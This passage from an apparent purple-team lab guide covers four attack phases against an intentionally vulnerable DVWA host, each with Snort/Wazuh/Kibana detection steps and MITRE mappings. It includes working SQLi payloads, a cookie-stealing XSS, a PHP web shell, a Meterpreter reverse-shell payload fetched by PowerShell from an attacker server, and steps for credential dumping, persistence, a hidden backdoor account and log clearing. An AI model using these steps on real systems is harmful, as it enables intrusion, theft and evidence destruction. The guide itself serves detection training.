nano /home/kali/DualShield_Evidence/SOC_Triage_Phase1.txt
# Severity: MEDIUM
# Document: Snort alerts, attacker IP, ports discovered, timestamps
```

**MITRE ATT&CK mapping for Phase 1:**
- T1595 — Active Scanning (Nmap)
- T1595.002 — Vulnerability Scanning (Nikto)
- T1590 — Gather Victim Network Info
- T1046 — Network Service Discovery (Gobuster)

---

## 9. Phase 2 — Web Application Exploitation

**Machine:** Kali 1 (192.168.248.129) — Attacker

### 9.1 Configure Burp Suite Proxy

1. Open Burp Suite: `burpsuite &`
2. Select **Temporary project -> Next -> Use Burp defaults -> Start Burp**
3. In Firefox: **Settings -> Network Settings -> Manual proxy**: `127.0.0.1:8080`
4. Check **Also use this proxy for HTTPS**
5. In Burp: **Proxy tab -> Intercept -> toggle ON**

### 9.2 SQL Injection — Manual Testing

1. In Firefox: `http://192.168.248.128/DVWA-master/login.php` -> login `admin`/`password`
2. Click **SQL Injection** in left menu

```
Test 1 — Normal:       Type: 1              -> Submit -> returns admin record
Test 2 — Error-based:  Type: 1'             -> Submit -> MySQL syntax error (confirms injectable)
Test 3 — Boolean dump: Type: 1' OR '1'='1   -> Submit -> returns ALL 5 user records
Test 4 — UNION:        Type: 1' UNION SELECT null, version() -- -  -> Submit -> shows MySQL version
```

### 9.3 SQL Injection — Automated with sqlmap

```bash
# Step 1: Capture request in Burp -> right-click -> Copy to file
# Save as: /home/kali/sqli_request.txt

# Step 2: Enumerate databases
sqlmap -r /home/kali/sqli_request.txt --dbs --batch
# Expected: dvwa, information_schema, mysql

# Step 3: List tables
sqlmap -r /home/kali/sqli_request.txt -D dvwa --tables --batch

# Step 4: Dump users table
sqlmap -r /home/kali/sqli_request.txt -D dvwa -T users --dump --batch \
  > /home/kali/sqli_results.txt
# Expected: usernames + MD5 password hashes (e.g. admin: 5f4dcc3b5aa765d61d8327deb882cf99)
```

### 9.4 Stored XSS Attack

1. In DVWA, click **XSS (Stored)**
2. Name field: `TestUser`
3. Message field:

```html
<script>alert('XSS Attack Successful! Your cookie: ' + document.cookie)</script>
```

4. Click **Sign Guestbook**

> **Expected:** Popup box shows session cookie. Payload persists on every page load.

### 9.5 Malicious File Upload — Web Shell

Create the web shell on Kali 1:

```bash
cat > /home/kali/shell.php << 'EOF'
<?php
if(isset($_GET['cmd'])) {
    echo '<pre>' . shell_exec($_GET['cmd']) . '</pre>';
}
?>
EOF
```

Upload via DVWA:
1. Click **File Upload** in left menu
2. Click **Choose File** -> select `/home/kali/shell.php`
3. Click **Upload**

> **Expected:** `../../hackable/uploads/shell.php succesfully uploaded!`

### 9.6 Remote Command Execution via Web Shell

```
http://192.168.248.128/DVWA-master/hackable/uploads/shell.php?cmd=whoami
http://192.168.248.128/DVWA-master/hackable/uploads/shell.php?cmd=ipconfig
http://192.168.248.128/DVWA-master/hackable/uploads/shell.php?cmd=tasklist
```

### 9.7 Detection Check — Snort, Apache Logs, Kibana

```bash
# On Kali 2
sudo cat /var/log/snort/alert_fast.txt
# Expected: Rules 1000003 (SQLi), 1000004 (UNION), 1000005 (XSS), 1000006 (PHP upload)

# Check Wazuh for Snort alerts
sudo cat /var/ossec/logs/alerts/alerts.json | grep -E "100203|100204|100205"
```

On Windows: check `C:\xampp\apache\logs\access.log` for attack payloads.

### 9.8 Write SOC Triage Report — Phase 2

```bash
nano /home/kali/DualShield_Evidence/SOC_Triage_Phase2.txt
# Severity: CRITICAL
# Document: SQLi evidence, XSS payload, web shell location, Snort rule IDs
```

**MITRE ATT&CK mapping for Phase 2:**
- T1190 — Exploit Public-Facing Application
- T1505.003 — Web Shell
- T1059 — Command and Scripting Interpreter

---

## 10. Phase 3 — Post-Exploitation

**Machine:** Kali 1 (192.168.248.129) — Attacker

### 10.1 Generate Meterpreter Payload

```bash
msfvenom \
  -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.248.129 \
  LPORT=4444 \
  -f exe \
  -o /home/kali/payload.exe
# Expected: Saved as: /home/kali/payload.exe
```

### 10.2 Set Up Metasploit Listener

```bash
msfconsole
# Wait 30-60 seconds for load

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.248.129
set LPORT 4444
show options    # verify settings
run
# Expected: [*] Started reverse TCP handler on 192.168.248.129:4444
```

### 10.3 Host Payload on Python HTTP Server

In a **second terminal** on Kali 1:

```bash
cd /home/kali/
python3 -m http.server 8888
# Expected: Serving HTTP on 0.0.0.0 port 8888
```

### 10.4 Download Payload to Windows via Web Shell

In Firefox on Kali 1, navigate to (all on one line):

```
http://192.168.248.128/DVWA-master/hackable/uploads/shell.php?cmd=powershell+-c+"Invoke-WebRequest+-Uri+'http://192.168.248.129:8888/payload.exe'+-OutFile+'C:\Windows\Temp\payload.exe'"
```

> **Verify:** Python HTTP server terminal shows `GET /payload.exe 200`

### 10.5 Execute Payload via Web Shell

```
http://192.168.248.128/DVWA-master/hackable/uploads/shell.php?cmd=C:\Windows\Temp\payload.exe
```

> **Expected in Metasploit:**
> ```
> [*] Meterpreter session 1 opened (192.168.248.129:4444 -> 192.168.248.128:XXXXX)
> meterpreter >
> ```

> **If session closes immediately:** Windows Defender killed payload.exe. Disable real-time protection: *Windows Security -> Virus & Threat Protection -> Manage Settings -> Real-time protection OFF*. Re-run steps 10.4 and 10.5.

### 10.6 Meterpreter Post-Exploitation Commands

```bash
getuid          # Current user context
sysinfo         # Hostname, OS, architecture
ps              # List all running processes
```

### 10.7 Privilege Escalation to SYSTEM

```bash
getsystem
# Expected: ...got system via technique 1 (Named Pipe Impersonation)

getuid
# Expected: Server username: NT AUTHORITY\SYSTEM
```

### 10.8 Credential Dumping (hashdump)

```bash
hashdump
# Expected: Administrator:500:aad3b435...:31d6cfe0...:::
#           user:1001:aad3b435...:8846f7ea...:::
```

### 10.9 Screenshot and Persistence via Scheduled Task

```bash
screenshot
# Saves JPEG to /home/kali/

run post/windows/manage/persistence_exe STARTUP=SCHEDULER DELAY=30 SESSION=1
# Creates a scheduled task with 30-second reconnection interval
```

### 10.10 Detection Check — Wazuh, Kibana, Snort

On Kali 2, search Kibana:

```
data.win.eventdata.parentImage: "*apache*"          # Apache spawning payload
data.win.eventdata.destinationPort: "4444"           # Reverse shell connection
data.win.system.eventID: "4672"                      # Privilege escalation
data.win.system.eventID: "4688"                      # Process creation
data.win.system.eventID: "4698"                      # Scheduled task
```

```bash
sudo cat /var/log/snort/alert_fast.txt | grep "Reverse Shell"
```

### 10.11 Write SOC Triage Report — Phase 3

```bash
nano /home/kali/DualShield_Evidence/SOC_Triage_Phase3.txt
# Severity: CRITICAL — INCIDENT CONFIRMED
# Document: Meterpreter session, getsystem, hashdump, Event IDs
```

**MITRE ATT&CK mapping for Phase 3:**
- T1059.001 — PowerShell
- T1059.003 — Windows Command Shell
- T1068 — Exploitation for Privilege Escalation
- T1055 — Process Injection (Meterpreter)
- T1003.002 — SAM Credential Dumping
- T1053.005 — Scheduled Task
- T1071.001 — Application Layer Protocol (C2)

---

## 11. Phase 4 — Persistence, Evasion, and C2

**Machine:** From Meterpreter session, drop to Windows shell with `shell` command.

### 11.1 Registry-Based Persistence

```cmd
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "C:\Windows\Temp\payload.exe" /f
```

Verify:

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
# Expected: WindowsUpdate -> C:\Windows\Temp\payload.exe
```

### 11.2 Hidden Administrator Account

```cmd
net user backdoor P@ssw0rd123! /add
net localgroup administrators backdoor /add
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList" /v "backdoor" /t REG_DWORD /d 0 /f
```

Verify:

```cmd
net user backdoor
# Expected: Account active: Yes, Group: Administrators
```

### 11.3 Event Log Clearing (Defense Evasion)

```cmd
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
```

> **KEY FINDING:** Clearing the Security log generates **Event ID 1102** ("The audit log was cleared") *before* the log is purged. Wazuh captures this event and forwards it to Elasticsearch before the data is destroyed. **The act of erasing evidence creates new evidence.**

### 11.4 C2 Beaconing Simulation

The Meterpreter persistence module (installed in 10.9) reconnects every 30 seconds. In Kibana, this appears as regularly-spaced outbound connection events to port 4444.

### 11.5 Detection Check — Event IDs 1102, 4720, 4732, 13

On Kali 2, search Kibana:

```
data.win.system.eventID: "1102"                        # Log cleared (CRITICAL)
data.win.system.eventID: "4720"                        # New user account created
data.win.system.eventID: "4732"                        # User added to admin group
data.win.eventdata.targetObject: "*CurrentVersion\Run*"  # Registry Run key modified
data.win.eventdata.destinationPort: "4444"             # C2 beaconing pattern
```

---

## 12. SOC Documentation and Incident Response

### 12.1 Create Evidence Folder

On Kali 2:

```bash
mkdir -p /home/kali/DualShield_Evidence/
```

On Kali 1:

```bash
cp /home/kali/nmap_results.txt /home/kali/DualShield_Evidence/
cp /home/kali/gobuster_results.txt /home/kali/DualShield_Evidence/
cp /home/kali/nikto_results.txt /home/kali/DualShield_Evidence/
cp /home/kali/sqli_results.txt /home/kali/DualShield_Evidence/
cp /home/kali/metasploit_session_notes.txt /home/kali/DualShield_Evidence/
```

### 12.2 Master Attack Timeline

```bash
nano /home/kali/DualShield_Evidence/MASTER_TIMELINE.txt
```

Fill in timestamps from Snort/Kibana for every attack action across all 4 phases.

### 12.3 Final Incident Response Report

```bash
nano /home/kali/DualShield_Evidence/FINAL_IR_REPORT.txt
```

Include: Executive summary, environment description, attack narrative (all 4 phases), IOCs, detection summary (19/19 matrix), SOAR automated response summary, MITRE ATT&CK mapping, remediation recommendations, lessons learned.

### 12.4 MITRE ATT&CK Mapping

| Phase | Technique ID | Name |
|---|---|---|
| 1 | T1595 | Active Scanning |
| 1 | T1595.002 | Vulnerability Scanning |
| 1 | T1590 | Gather Victim Network Info |
| 1 | T1046 | Network Service Discovery |
| 2 | T1190 | Exploit Public-Facing Application |
| 2 | T1505.003 | Web Shell |
| 3 | T1059.001 | PowerShell |
| 3 | T1059.003 | Windows Command Shell |
| 3 | T1071.001 | Application Layer Protocol |
| 3 | T1068 | Exploitation for Privilege Escalation |
| 3 | T1055 | Process Injection |
| 3 | T1003.002 | SAM Credential Dumping |
| 3 | T1053.005 | Scheduled Task |
| 4 | T1547.001 | Registry Run Keys |
| 4 | T1136.001 | Create Local Account |
| 4 | T1070.001 | Clear Windows Event Logs |
| 4 | T1036 | Masquerading |
| 4 | T1564.002 | Hidden Users |
| 4 | T1571 | Non-Standard Port |
| 4 | T1041 | Exfiltration Over C2 Channel |

---

## 13. Troubleshooting

| Issue | Symptom | Fix |
|---|---|---|
| DVWA DB error | `Access denied for user 'dvwa'@'localhost'` | Change `db_user` from `'dvwa'` to `'root'` in `config.inc.php` |
| Elastic password lost | Password not saved during installation | `sudo /usr/share/elasticsearch/bin/elasticsearch-reset-password -u elastic` |
| Kibana token expired | Enrollment token error after 30 min | Use service account token method (Section 4.5) instead of enrollment tokens |
| Snort 3 validation errors | Missing rule files or Lua syntax errors | Check `snort.lua` syntax; ensure `local.rules` exists at `/etc/snort/local.rules` |
| Wazuh Agent Disconnected | Agent shows Disconnected on Kali 2 | `sudo ufw allow 1514/tcp && sudo ufw allow 1515/tcp` then restart Windows Wazuh service |
| Meterpreter closes instantly | Session opens then dies in 2-3 seconds | Disable Windows Defender real-time protection, re-run payload delivery |
| Kibana shows no data | Discover page is empty | Verify Filebeat is running: `sudo systemctl status filebeat`. If SSL errors, add `ssl.verification_mode: none` to filebeat.yml |
| Snort 3 not seeing all traffic | Only broadcast/own traffic visible | Enable promiscuous mode in VMware .vmx: `ethernet0.noPromisc = "FALSE"` |
| Snort 3 alerts not in Wazuh | Kibana shows no Snort alerts | Verify decoder and local rules are in place (Section 7); restart Wazuh manager |
| Active Response not triggering | No iptables rule appears after attack | Check `ossec.log` for errors; verify `rules_group` matches `snort3,` (with trailing comma); restart Wazuh manager |
| firewall-drop script missing | `/var/ossec/active-response/bin/firewall-drop` not found | Run `sudo find /var/ossec -name "firewall*"` to locate it; reinstall Wazuh manager if missing |
| iptables block not auto-removing | DROP rule persists after timeout | Verify `<timeout_allowed>yes</timeout_allowed>` is set in the command block; manually clear with `sudo iptables -D INPUT -s 192.168.248.129 -j DROP` |

---

## 14. Quick Reference — Service Startup Commands

Run these on **Kali 2** at the start of every lab session:

```bash
# Start all defensive services
sudo systemctl start elasticsearch
sudo systemctl start kibana
sudo systemctl start wazuh-manager
sudo systemctl start filebeat

# Start Snort 3 (replace eth0 with your interface)
sudo snort -c /etc/snort/snort.lua -i eth0 -A alert_fast -l /var/log/snort

# Or run Snort 3 as a daemon
sudo snort -c /etc/snort/snort.lua -i eth0 -A alert_fast -l /var/log/snort -D

# Verify all services
sudo systemctl status elasticsearch kibana wazuh-manager filebeat
```

On **Windows 10** (XAMPP Control Panel):
1. Start **Apache** -> green
2. Start **MySQL** -> green
3. Verify: `http://localhost/DVWA-master` loads

---

## 15. Evidence Files Summary

| Machine | File Path | Contents |
|---|---|---|
| Kali 1 | `/home/kali/nmap_results.txt` | Nmap aggressive scan output |
| Kali 1 | `/home/kali/gobuster_results.txt` | Discovered web directories |
| Kali 1 | `/home/kali/nikto_results.txt` | Web vulnerability findings |
| Kali 1 | `/home/kali/sqli_request.txt` | Burp Suite captured request |
| Kali 1 | `/home/kali/sqli_results.txt` | sqlmap database dump |
| Kali 1 | `/home/kali/shell.php` | PHP web shell source |
| Kali 1 | `/home/kali/payload.exe` | Meterpreter reverse TCP payload |
| Kali 1 | `/home/kali/metasploit_session_notes.txt` | Post-exploitation session log |
| Kali 2 | `/var/log/snort/alert_fast.txt` | Snort 3 IDS alert log (fast format) |
| Kali 2 | `/var/log/snort/alert_json.txt` | Snort 3 IDS alert log (JSON format) |
| Kali 2 | `/var/ossec/logs/alerts/alerts.json` | Wazuh alerts (including Snort 3) |
| Kali 2 | `/var/ossec/logs/active-responses.log` | SOAR auto-block/unblock events |
| Kali 2 | `/home/kali/DualShield_Evidence/` | All SOC triage and IR reports |
| Windows | `C:\xampp\apache\logs\access.log` | Apache HTTP request log |

---

## 16. Project Completion Checklist

### Lab Setup
- [ ] VMware Host-Only network configured (192.168.248.0/24)
- [ ] Kali 1 on network — IP: 192.168.248.129
- [ ] Windows 10 on network — IP: 192.168.248.128
- [ ] Kali 2 on network — IP: 192.168.248.130
- [ ] Promiscuous mode enabled on Kali 2 (VMware .vmx or `ip link set`)
- [ ] DVWA accessible at `http://192.168.248.128/DVWA-master` (security: Low)
- [ ] Elasticsearch running on Kali 2 (port 9200, HTTPS enabled)
- [ ] Kibana running on Kali 2 (port 5601) — can log in with service account token
- [ ] Snort 3 IDS running with 7 custom rules loaded
- [ ] Snort 3 + Wazuh integration configured (decoder + local rules)
- [ ] SOAR: Wazuh Active Response configured in ossec.conf (firewall-drop command)
- [ ] SOAR: iptables DROP rule appears within 5s of Snort alert firing
- [ ] SOAR: Auto-unblock confirmed after 300s timeout
- [ ] SOAR: active-responses.log shows block/unblock events
- [ ] Wazuh Agent on Windows -> Active on Kali 2
- [ ] Filebeat running — Windows events visible in Kibana

### Attack Phases
- [ ] Phase 1: Nmap, Gobuster, Nikto completed — results saved
- [ ] Phase 2: SQL Injection exploited — database dumped
- [ ] Phase 2: XSS payload injected — session cookie captured
- [ ] Phase 2: Web shell uploaded — remote execution confirmed
- [ ] Phase 3: Meterpreter reverse shell obtained — SYSTEM privileges
- [ ] Phase 3: hashdump completed — password hashes saved
- [ ] Phase 3: Scheduled task persistence installed
- [ ] Phase 4: Registry Run key persistence installed
- [ ] Phase 4: Backdoor admin account created and hidden
- [ ] Phase 4: Event logs cleared — Event ID 1102 captured by Wazuh

### Detection & Documentation
- [ ] Snort 3 alerts saved — `/var/log/snort/alert_fast.txt`
- [ ] Wazuh Snort alerts visible — `rule.groups: snort3` in Kibana
- [ ] SOAR active response log saved — `/var/ossec/logs/active-responses.log`
- [ ] Kibana shows all critical Event IDs (1102, 4672, 4688, 4698, 4720, 4732)
- [ ] SOC Triage Report — Phase 1 (MEDIUM)
- [ ] SOC Triage Report — Phase 2 (CRITICAL)
- [ ] SOC Triage Report — Phase 3 (CRITICAL)
- [ ] Master Attack Timeline with timestamps
- [ ] Final Incident Response Report with IOCs and remediation
- [ ] MITRE ATT&CK mapping completed (20 techniques)
- [ ] Screenshots taken of Kibana dashboards

---

> **Detection rate: 19/19 — 100%. Automated response: attacker IP blocked within 5 seconds. Every attack leaves evidence. Attackers cannot be invisible — they can only hope defenders aren't looking.**
